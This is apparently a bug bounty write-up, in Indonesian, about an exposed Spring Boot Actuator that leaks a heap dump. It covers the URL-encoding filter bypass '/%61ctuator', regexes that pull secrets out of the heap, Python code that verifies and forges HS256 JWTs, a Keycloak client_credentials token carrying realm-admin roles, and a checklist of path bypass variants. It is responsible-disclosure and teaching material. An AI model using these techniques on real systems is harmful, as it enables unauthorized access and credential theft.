---
title: "[BUG BOUNTY] Unauthenticated Spring Boot Actuator to JWT Forgery and Keycloak Realm Admin"
date: 2026-12-11T02:50:00+07:00
url: /wu-spring-boot-actuator-heapdump/
author: Danang Avan Maulana
authors: [dalpan]
categories: [Bug Bounty, Infosec]
tags: [Bug Bounty, Spring Boot, Actuator, Heap Dump, JWT, Keycloak, Writeup]
description: "Writeup temuan bug bounty: Spring Boot Actuator terbuka tanpa autentikasi, bypass filter dengan URL encoding, heap dump yang membocorkan kunci JWT dan client secret Keycloak, sampai pembuktian JWT forgery dan service account realm-admin."
cover:
  image: cover.png
  alt: "Heap dump yang memperlihatkan secret tersensor"
  relative: true
---

Ada satu jenis temuan yang selalu bikin saya geleng-geleng kepala: bukan karena teknisnya rumit, tapi justru karena **terlalu sederhana untuk sampai sejauh itu**. Temuan ini salah satunya.

Di tulisan ini saya bedah salah satu temuan saya di program bug bounty. Akar masalahnya cuma satu baris konfigurasi Spring Boot. Dampaknya merembet sampai ke pemalsuan token autentikasi gateway dan service account dengan hak *realm admin* di identity provider.

<div class="callout">
<p class="callout-h">Catatan disclosure</p>
<p>Temuan ini dilaporkan lewat program bug bounty resmi dan sudah diperbaiki. Nama institusi, domain, host internal, nama aplikasi, dan semua nilai rahasia sengaja disamarkan. Semua angka dan potongan output di bawah sudah disensor atau dibulatkan.</p>
</div>

<div class="callout">
<p class="callout-h">tl;dr</p>
<ul>
<li>Dua host produksi mengekspos <b>Spring Boot Actuator tanpa autentikasi</b>, termasuk <code>/actuator/heapdump</code>.</li>
<li>Host kedua memblokir path <code>/actuator</code>, tapi filternya bisa dilewati dengan <b>URL encoding</b>: <code>/%61ctuator</code>.</li>
<li>Heap dump berisi <b>kunci penandatangan JWT (HS256)</b>, kredensial database, API key internal, <b>client secret Keycloak</b>, token pengguna yang masih berlaku, dan alamat email pengguna.</li>
<li>Host pertama: kunci JWT dipakai untuk <b>memalsukan token</b>, dan 6 dari 6 endpoint yang sebelumnya menolak akses jadi terbuka.</li>
<li>Host kedua: client secret menghasilkan token service account dengan role <b>realm-admin</b> dan <b>impersonation</b>.</li>
</ul>
</div>

## Recon: endpoint yang seharusnya tidak pernah publik

Spring Boot Actuator adalah fitur bawaan untuk memantau dan mengelola aplikasi: health check, metrik, konfigurasi, mapping endpoint, sampai **heap dump** dan **thread dump**. Fitur ini sangat berguna di lingkungan internal. Masalahnya muncul ketika semua endpoint-nya diekspos ke internet tanpa autentikasi.

Di host pertama, sebuah API gateway berbasis Spring Cloud Gateway, cukup satu request:

```http
GET /actuator HTTP/1.1
Host: gateway.████.co.id

HTTP/1.1 200 OK
{"_links":{"self":...,"beans":...,"env":...,"configprops":...,
 "heapdump":...,"threaddump":...,"mappings":...,"refresh":...}}
```

Lebih dari dua puluh endpoint manajemen terbuka, termasuk `env`, `configprops`, `beans`, `mappings`, `threaddump`, dan yang paling berbahaya, `heapdump`. Pola ini hampir selalu berarti konfigurasinya kurang lebih seperti ini:

```properties
management.endpoints.web.exposure.include=*
```

tanpa Spring Security yang melindungi path management.

### Host kedua: filter yang terlalu literal

Host kedua, sebuah gateway user management, sekilas terlihat lebih aman. Request ke `/actuator/health` tidak mendapat respons sama sekali. Koneksinya langsung diputus, jadi ada filter di depannya.

Tapi filter seperti ini sering mencocokkan path secara **literal**, sebelum path dinormalisasi. Jadi saya coba mengganti satu huruf dengan bentuk percent-encoding-nya:

```http
GET /%61ctuator HTTP/1.1          # %61 = 'a'
Host: svc.████.co.id

HTTP/1.1 200 OK
{"_links":{"self":{"href":".../%61ctuator"},"health":...,
 "heapdump":...,"threaddump":...,"info":...,"metrics":...}}
```

Lolos. Filter di depan melihat string `/%61ctuator`, yang tidak sama dengan `/actuator`, jadi request diteruskan. Di belakang, aplikasi men-decode path menjadi `/actuator` dan melayaninya dengan normal. Endpoint `info` bahkan dengan jujur menyebut profil aplikasinya: `prod`.

Pelajarannya klasik: **jangan memblokir path di satu lapisan, lalu menormalisasinya di lapisan lain.** Pemblokiran harus dilakukan setelah path dinormalisasi, atau lebih baik lagi, endpoint management tidak pernah diekspos ke jaringan publik sama sekali.

## Heap dump: memori aplikasi dalam satu file

`/actuator/heapdump` mengembalikan file **HPROF**, yaitu snapshot seluruh heap JVM saat itu. Di dua host ini ukurannya puluhan sampai ratusan megabyte. Isinya semua objek yang sedang hidup di memori: konfigurasi, string, request yang sedang diproses, token, dan apa pun yang kebetulan belum di-garbage collect.

Satu catatan teknis kalau kamu mengunduh file sebesar ini: baca respons **per chunk**, jangan sekaligus. Dump dibuat ulang setiap request, jadi ukurannya berubah-ubah dan resume berdasarkan offset tidak aman. Kalau gagal, ulangi dari awal.

```python
with urllib.request.urlopen(req, timeout=60) as r, open(path + ".part", "wb") as f:
    while chunk := r.read(1 << 20):      # 1 MB per operasi socket
        f.write(chunk)
# validasi: file HPROF selalu diawali "JAVA PROFILE"
```

Untuk analisis cepat, alat berat seperti Eclipse MAT belum diperlukan. Pencarian pola biner sudah cukup untuk menemukan rahasia yang disimpan sebagai string:

```python
data = open("dump.hprof", "rb").read()
re.search(rb"jdbc:(postgresql|oracle|mysql)://[^\x00]{6,140}", data)      # koneksi DB
re.finditer(rb"client_secret=([0-9a-fA-F\-]{16,64})", data)              # body OAuth
re.finditer(rb"eyJ[\w-]{10,}\.eyJ[\w-]{10,}\.[\w-]{10,}", data)           # JWT
```

Satu jebakan yang perlu diperhatikan: di heap, nilai sebuah properti jarang menempel langsung setelah nama kuncinya. Yang sering terlihat adalah `jwtSecret`, beberapa byte metadata, lalu baru nilainya. Jadi pencarian perlu dilakukan dalam jendela beberapa ratus byte setelah nama kunci, sambil membuang kandidat yang ternyata nama kunci itu sendiri atau placeholder seperti `${...}`.

Hasilnya (disensor):

| Host | Yang ditemukan di heap |
|---|---|
| Gateway | `jwtSecret` (kunci HS256), URL + username + password database PostgreSQL internal, API key service internal, daftar host dan URL service internal |
| User management | `client_id` dan `client_secret` milik sebuah client Keycloak, puluhan access token dan refresh token yang masih berlaku, puluhan alamat email pengguna, daftar host internal |

Pada titik ini, temuannya sudah serius karena kredensial produksi bocor. Tapi di program bug bounty, "kredensial bocor" yang tidak dibuktikan dampaknya sering diperdebatkan. Jadi langkah berikutnya adalah membuktikan dampaknya **seminimal mungkin dan tanpa mengubah data apa pun**.

## Dampak A: memalsukan JWT gateway

### Langkah 1: pastikan kuncinya benar-benar aktif

Sebelum memalsukan apa pun, saya perlu bukti bahwa string yang ditemukan memang kunci yang sedang dipakai, bukan sisa konfigurasi lama. Caranya: heap juga berisi beberapa JWT asli yang diterbitkan gateway. Kalau signature token asli itu bisa dihitung ulang dengan kunci yang ditemukan, berarti kuncinya aktif.

Ada satu kejutan kecil. Nilai `jwtSecret` terlihat seperti string hex 64 karakter, tapi kunci HMAC yang benar ternyata adalah hasil **base64-decode** dari string itu (48 byte), bukan hex-decode dan bukan string mentahnya. Karena itu, uji semua kemungkinan turunan kunci terhadap token nyata:

```python
candidates = {
    "b64decode": base64.b64decode(secret + "=" * (-len(secret) % 4)),
    "hexdecode": bytes.fromhex(secret),
    "ascii":     secret.encode(),
}
for name, key in candidates.items():
    sig = base64.urlsafe_b64encode(
        hmac.new(key, f"{h}.{p}".encode(), hashlib.sha256).digest()).rstrip(b"=")
    if hmac.compare_digest(sig.decode(), s):
        print("cocok:", name)
```

Semua JWT asli di heap cocok dengan turunan `b64decode`. Kuncinya terbukti aktif.

### Langkah 2: tiru skema token asli, lalu bandingkan

Token palsu dibuat dengan **skema klaim yang sama persis** dengan token asli di heap: `user_id`, `channel`, `client_address`, `token_type`, `client_id`, `iat`, dan `exp`, dengan masa berlaku singkat. Lalu setiap endpoint diuji dua kali, tanpa token dan dengan token palsu:

```text
endpoint                         tanpa token   token palsu   hasil
/api/████/branch/test            400           200           BYPASS
/api/████/actuator/health        400           200           BYPASS
/api/████/v3/api-docs            400           200           BYPASS
/api/████/branch/all-status      400           200           BYPASS   <- status link ribuan kantor cabang
/api/████/all/████               400           200           BYPASS   <- monitoring perangkat data center
/api/████/getall/email           400           200           BYPASS
```

Enam dari enam endpoint yang sebelumnya menolak akses (`Sorry, user not authorized`) jadi terbuka. Salah satunya mengembalikan status jaringan ribuan kantor cabang: jenis link utama dan cadangan, provider, layanan, dan status naik-turunnya. Ini peta infrastruktur jaringan yang sangat berharga bagi penyerang.

### Langkah 3: kontrol negatif

Supaya laporan tidak bisa dibantah dengan "mungkin endpoint-nya memang tidak memvalidasi token", saya kirim token yang **signature-nya sengaja dirusak**. Hasilnya: ditolak. Artinya gateway memang memvalidasi signature, dan bypass ini **sepenuhnya bergantung pada kunci yang bocor**. Satu request kontrol seperti ini sering jadi pembeda antara laporan yang diterima dan laporan yang diperdebatkan berminggu-minggu.

## Dampak B: client secret Keycloak menjadi realm-admin

Di host kedua, `client_secret` muncul berkali-kali di heap sebagai bagian dari body request OAuth yang sedang diproses aplikasi. Untuk membuktikan dampaknya cukup satu request `client_credentials`. Ini hanya penerbitan token, bukan perubahan data:

```http
POST /…/realms/████/protocol/openid-connect/token
Content-Type: application/x-www-form-urlencoded

grant_type=client_credentials&client_id=████&client_secret=████

HTTP/1.1 200 OK
{"access_token":"eyJ…","expires_in":1800, …}
```

Isi token service account itu yang membuat temuan ini naik kelas. Di klaim `resource_access.realm-management.roles` terdapat **19 role**, antara lain:

```text
realm-admin        impersonation      manage-users
manage-clients     manage-realm       manage-identity-providers
create-client      manage-authorization  ...
```

`realm-admin` dan `impersonation` pada sebuah service account berarti pemegang client secret itu secara efektif menguasai seluruh realm: bisa membuat atau mengubah user, mengubah client, mengganti identity provider, dan menyamar sebagai user mana pun. Saya **berhenti di sini**. Tidak ada enumerasi user, tidak ada pemanggilan Admin API. Role di dalam token sudah cukup sebagai bukti.

## Etika pengujian

Beberapa prinsip yang saya pegang selama pengujian, dan saya sarankan untuk sesama hunter:

- **Read-only.** Tidak ada request yang mengubah data ke endpoint bisnis. Request yang mengubah state hanya penerbitan token OAuth.
- **Identitas jelas.** Setiap request membawa header riset sesuai aturan program, supaya trafik pengujian bisa dibedakan dari serangan sungguhan.
- **Bukti minimal.** Satu token palsu dengan masa berlaku singkat, satu kontrol negatif, satu token service account, lalu berhenti.
- **Perlakukan dump sebagai data paling sensitif yang pernah kamu pegang.** Heap dump berisi kredensial produksi dan data pengguna. Simpan secukupnya, jangan dibagikan selain ke pihak program, dan hapus setelah laporan selesai.
- **Sensor di laporan publik.** Writeup ini tidak memuat satu pun nilai rahasia, host, atau identitas pengguna.

## Root cause dan perbaikan

Satu akar masalah, dua host, dampak berlapis. Rekomendasi yang saya sampaikan di laporan:

**1. Actuator jangan diekspos ke publik.**

```properties
# hanya yang benar-benar dibutuhkan load balancer
management.endpoints.web.exposure.include=health
# pindahkan management ke port terpisah yang hanya bisa diakses jaringan internal
management.server.port=8081
```

Matikan `heapdump` dan `threaddump` di produksi. Nama properti untuk menonaktifkan endpoint berbeda antar versi Spring Boot, jadi cek dokumentasi versi yang dipakai. Kalau memang harus diekspos, wajibkan autentikasi lewat Spring Security untuk seluruh path management.

**2. Normalisasi path sebelum memfilter.** Aturan WAF, reverse proxy, atau filter yang mencocokkan string literal bisa dilewati dengan percent-encoding, matrix parameter (`;`), atau variasi huruf besar-kecil. Filter harus bekerja pada path yang sudah dinormalisasi, sama seperti yang dilihat aplikasi.

**3. Rotasi semua yang bocor.** Kunci JWT, client secret, kredensial database, dan API key. Invalidasi semua token dan sesi yang mungkin sudah terekspos.

**4. Least privilege untuk service account.** Service account aplikasi hampir tidak pernah butuh `realm-admin`, apalagi `impersonation`. Berikan hanya role yang dipakai.

**5. Pertimbangkan kunci asimetris untuk JWT.** Dengan HS256, kunci yang sama dipakai untuk menandatangani dan memverifikasi, jadi bocor di satu tempat berarti siapa pun bisa membuat token. Dengan RS256 atau ES256, service yang hanya memverifikasi cukup memegang public key. Kalau service seperti itu bocor, penyerang tidak otomatis bisa memalsukan token.

**6. Audit layanan lain.** Konfigurasi seperti ini jarang hanya muncul di satu aplikasi. Biasanya ia ikut terbawa dari template project.

## Checklist untuk hunter

- [ ] Cek `/actuator`, `/actuator/env`, `/actuator/heapdump`, juga prefix lain seperti `/manage`, `/management`, `/admin/actuator`, dan versi lama `/env`, `/heapdump`.
- [ ] Kalau diblokir, coba variasi normalisasi: `/%61ctuator`, `/actuator;/`, `/;/actuator`, `//actuator`, `/ACTUATOR`.
- [ ] Unduh heap dump per chunk dan validasi magic `JAVA PROFILE`.
- [ ] Cari rahasia dengan jendela setelah nama kunci, jangan hanya regex global.
- [ ] Verifikasi kunci terhadap token nyata di heap sebelum memalsukan apa pun.
- [ ] Buktikan dampak secara minimal, sertakan kontrol negatif, lalu berhenti.

---

Temuan seperti ini bukan soal skill eksploitasi yang canggih. Ini soal satu baris konfigurasi default yang terbawa sampai produksi, ditambah filter yang memeriksa path secara terlalu literal, ditambah service account yang diberi hak terlalu besar. Masing-masing kesalahan kecil. Begitu ketiganya bertemu, sebuah endpoint monitoring berubah menjadi kunci ke gateway dan identity provider.

Kalau kamu menemukan pola yang mirip di program bug bounty lain, atau mau diskusi soal analisis heap dump, mampir ke [Discord TegalSec](https://discord.gg/cyKWK59aUC).

**Referensi**

- Spring Boot Documentation, [Production-ready Features: Endpoints](https://docs.spring.io/spring-boot/reference/actuator/endpoints.html)
- Keycloak Documentation, [Server Administration Guide: Realm management roles](https://www.keycloak.org/docs/latest/server_admin/)
- OWASP, [JSON Web Token Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/JSON_Web_Token_for_Java_Cheat_Sheet.html)
- CWE-215, [Insertion of Sensitive Information Into Debugging Code](https://cwe.mitre.org/data/definitions/215.html)
